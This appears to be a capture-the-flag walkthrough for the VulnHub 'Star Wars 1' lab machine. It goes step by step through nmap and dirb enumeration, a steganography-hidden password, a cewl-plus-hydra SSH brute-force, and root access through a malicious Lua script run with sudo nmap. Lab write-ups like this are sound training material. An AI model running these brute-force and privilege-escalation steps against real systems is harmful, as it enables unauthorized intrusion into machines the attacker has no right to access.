# VulnHub - Star Wars 1
---

## Reconnaissance

### Host Discovery

We start by running `netdiscover` to identify live hosts on the network.

```bash
sudo netdiscover
```

From the results, we identify our target machine at `192.168.10.8`.

### Port Scanning

We run an aggressive Nmap scan against the target to enumerate open ports and services.

```bash
nmap 192.168.10.8 -A
```

The scan reveals two open ports:

- **Port 22** - OpenSSH 7.9p1 (Debian)
- **Port 80** - Apache httpd 2.4.38

Since a web server is running, we move to browser-based enumeration next.

---

## Web Enumeration

### robots.txt

Navigating to the web server at `http://192.168.10.8`, we find a page with two images. A good first step when assessing any web application is to check `robots.txt`, which often contains hints about hidden directories.

```
http://192.168.10.8/robots.txt
```

The file references the path `/r2d2`, hinting that something of interest exists there.

<img width="1916" height="860" alt="Screenshot From 2026-02-21 13-14-46" src="https://github.com/user-attachments/assets/4ab1aee4-1b0e-40af-95fe-4c9c01c63fe9" />

### /r2d2

Visiting `http://192.168.10.8/r2d2` presents us with a web page. We save it for further analysis and keep the page itself in mind for later use.

### Steganography

<img width="1198" height="933" alt="Screenshot From 2026-02-21 13-08-49" src="https://github.com/user-attachments/assets/d731b6a3-5b4f-4a62-b9e6-c3ddc11e81bc" />

The image downloaded from the page is analyzed using the online steganography tool at `http://stylesuxx.github.io/steganography/`. This reveals a hidden password embedded within the image.


### Directory Brute-Forcing

We run `dirb` against the web server to discover additional files and directories.

```bash
dirb http://192.168.10.8
```

This uncovers a file called `users.js`, which contains two usernames:

```
skywalker
han
```

---

## Initial Access

### SSH Login as han

Using the two discovered usernames and the password extracted via steganography, we attempt SSH connections. The credentials work for the user `han`.

```bash
ssh han@192.168.10.8
```

### Exploring han's Home Directory

After logging in, we list all files including hidden ones.

```bash
ls -la
```

We find a hidden directory called `.secrets` containing a file `note.txt`.

```bash
cat ~/.secrets/note.txt
```

The note reads:

```
Anakin is a cewl kid.
```

The word "cewl" is a direct reference to the `cewl` tool, which is used to generate wordlists by crawling web pages.

### Exploring Other Users

Checking the `/home` directory, we find two other users: `skywalker` and `Darth`. Inside `Darth`'s `.secrets` directory there is a Python script called `evil.py`, but it is not immediately useful.

---

## Lateral Movement

### Cracking skywalker's Password with cewl + Hydra

Since the `/r2d2` page contains Star Wars-themed content and the note hinted at `cewl`, we generate a wordlist from that page and use it to brute-force `skywalker`'s SSH password.

```bash
cewl http://192.168.10.8/r2d2 > wordlist.txt
hydra -l skywalker -P wordlist.txt 192.168.10.8 ssh
```

Hydra successfully finds the password:

```
login: skywalker   password: tatooine
```

### SSH Login as skywalker

From the `han` session, we switch to the `skywalker` user.

```bash
su skywalker
```

Checking `skywalker`'s `.secrets` directory reveals another `note.txt`:

```
Darth must take up the job of being a good father
```

This hints that the path forward involves the `Darth` user and the `evil.py` script.

### Finding Darth's Password

By examining the `.bash_history` files of both `han` and `skywalker`, we piece together fragments that combine to form `Darth`'s password:

```
luke12clone50
```

We switch to the `Darth` user:

```bash
su Darth
```

---

## Privilege Escalation

### Sudo Enumeration

We check what commands `Darth` is allowed to run with `sudo`.

```bash
sudo -l
```

The output shows:

```
User Darth may run the following commands on starwars:
    (ALL) NOPASSWD: /usr/bin/nmap
```

`Darth` can run `nmap` as root without a password. This is a well-known privilege escalation vector because older versions of `nmap` support the `--script` flag, which can execute Lua scripts with the privileges of the process running `nmap`.

### Exploiting nmap for Root Shell

We craft a malicious Nmap script that spawns a shell and execute it with `sudo`.

```bash
echo "os.execute('/bin/sh')" > /tmp/root.nse
sudo nmap --script=/tmp/root.nse
```

This invokes `nmap` as root, which in turn executes our Lua script, dropping us into a root shell.

---
